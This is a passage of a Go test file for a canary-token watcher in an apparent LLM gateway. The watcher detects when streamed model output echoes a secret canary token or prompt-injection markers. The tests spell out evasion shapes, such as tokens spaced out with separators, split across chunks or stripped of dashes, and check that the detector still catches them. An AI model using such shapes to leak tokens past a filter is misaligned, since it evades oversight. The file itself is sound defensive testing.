		var buf bytes.Buffer
		logger := slog.New(slog.NewTextHandler(&buf, nil))
		w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionLog, "stream", infra.NewMetrics(), logger)
		w.FilterContent("[NENYA: INJECTION NEUTRALIZED] seen")
		w.FilterContent("[NENYA: INJECTION NEUTRALIZED] repeated")
		if n := count(&buf, "sanitize_marker_echo"); n != 1 {
			t.Fatalf("echo log lines = %d, want exactly 1:\n%s", n, buf.String())
		}
	})

	t.Run("unarmed logs nothing", func(t *testing.T) {
		var buf bytes.Buffer
		logger := slog.New(slog.NewTextHandler(&buf, nil))
		w := NewCanaryWatcher("", config.CanaryActionLog, "stream", infra.NewMetrics(), logger)
		w.FilterContent("the canary and [NENYA: INJECTION NEUTRALIZED] mention")
		if strings.Contains(buf.String(), "model output narrates a gateway marker") {
			t.Fatalf("unarmed watcher must not log noise:\n%s", buf.String())
		}
	})
}

// TestCanaryWatcherNormalizedTrip pins the normalized echo path on the
// stream (Plane NENYA-454): a separator-laced token echo trips the
// watcher even when it straddles delta frames, in log and block mode —
// the exact-substring match stays the cheap primary path inside the
// shared matcher.
func TestCanaryWatcherNormalizedTrip(t *testing.T) {
	token := pipeline.GenerateCanary("")
	spaced := strings.Join(strings.Split(token, ""), " ")

	t.Run("laced echo trips in log mode", func(t *testing.T) {
		w := NewCanaryWatcher(token, config.CanaryActionLog, "stream", infra.NewMetrics(), nil)
		// Split the laced echo mid-token so the match must form across
		// deltas in the sliding window.
		for i := 0; i < len(spaced); i += 7 {
			end := i + 7
			if end > len(spaced) {
				end = len(spaced)
			}
			if _, action, _ := w.FilterContent(spaced[i:end]); action != ActionPass {
				t.Fatalf("log mode must pass content, got %v", action)
			}
		}
		if !w.Tripped {
			t.Fatal("the laced echo must trip the watcher")
		}
	})

	t.Run("dash-stripped echo shorter than the raw token still trips", func(t *testing.T) {
		// The default token carries prefix dashes ("NENYA-REQ-"+32hex =
		// 42 bytes); a separator-stripped echo loses them, so its raw
		// span (40 runes) is SHORTER than len(token). The retired
		// windowN<token-length guard early-returned pass on exactly
		// this shape — this pin keeps the guard retired (NENYA-454
		// review): re-adding the guard makes this test FAIL.
		stripped := strings.ReplaceAll(token, "-", "")
		if len(stripped) >= len(token) {
			t.Skipf("token shape changed: stripped span %d not shorter than %d", len(stripped), len(token))
		}
		w := NewCanaryWatcher(token, config.CanaryActionLog, "stream", infra.NewMetrics(), nil)
		if _, action, _ := w.FilterContent(stripped); action != ActionPass {
			t.Fatalf("log mode must pass content, got %v", action)
		}
		if !w.Tripped {
			t.Fatal("the dash-stripped echo (raw span < len(token)) must trip — the windowN guard must stay retired")
		}
	})

	t.Run("laced echo blocks in block mode", func(t *testing.T) {
		w := NewCanaryWatcher(token, config.CanaryActionBlock, "stream", infra.NewMetrics(), nil)
		if _, action, _ := w.FilterContent(spaced); action != ActionBlock {
			t.Fatalf("block mode must block a laced echo, got %v", action)
		}
	})
}

// TestCanaryWatcherWindowBounded proves the sliding window stays
// memory-bounded under the normalized matcher (Plane NENYA-454): a
// long stream of pure separators must never grow the window past its
// cap, and a laced echo arriving afterwards still trips.
func TestCanaryWatcherWindowBounded(t *testing.T) {
	token := pipeline.GenerateCanary("")
	spaced := strings.Join(strings.Split(token, ""), " ")
	w := NewCanaryWatcher(token, config.CanaryActionLog, "stream", infra.NewMetrics(), nil)
	flood := strings.Repeat(strings.Repeat("-|_.*", 2)+" \t\n", 200) // separators only, 2,600 runes per feed
	for i := 0; i < 12; i++ {                                        // ~31k separator runes total
		if _, action, _ := w.FilterContent(flood); action != ActionPass {
			t.Fatalf("separator flood must pass, got %v", action)
		}
		if len(w.window) > exfilWindowRunes {
			t.Fatalf("window grew past the cap: %d > %d", len(w.window), exfilWindowRunes)
		}
	}
	if _, action, _ := w.FilterContent(spaced); action != ActionPass {
		t.Fatalf("log mode must pass, got %v", action)
	}
	if !w.Tripped {
		t.Fatal("the laced echo after the flood must still trip")
	}
}
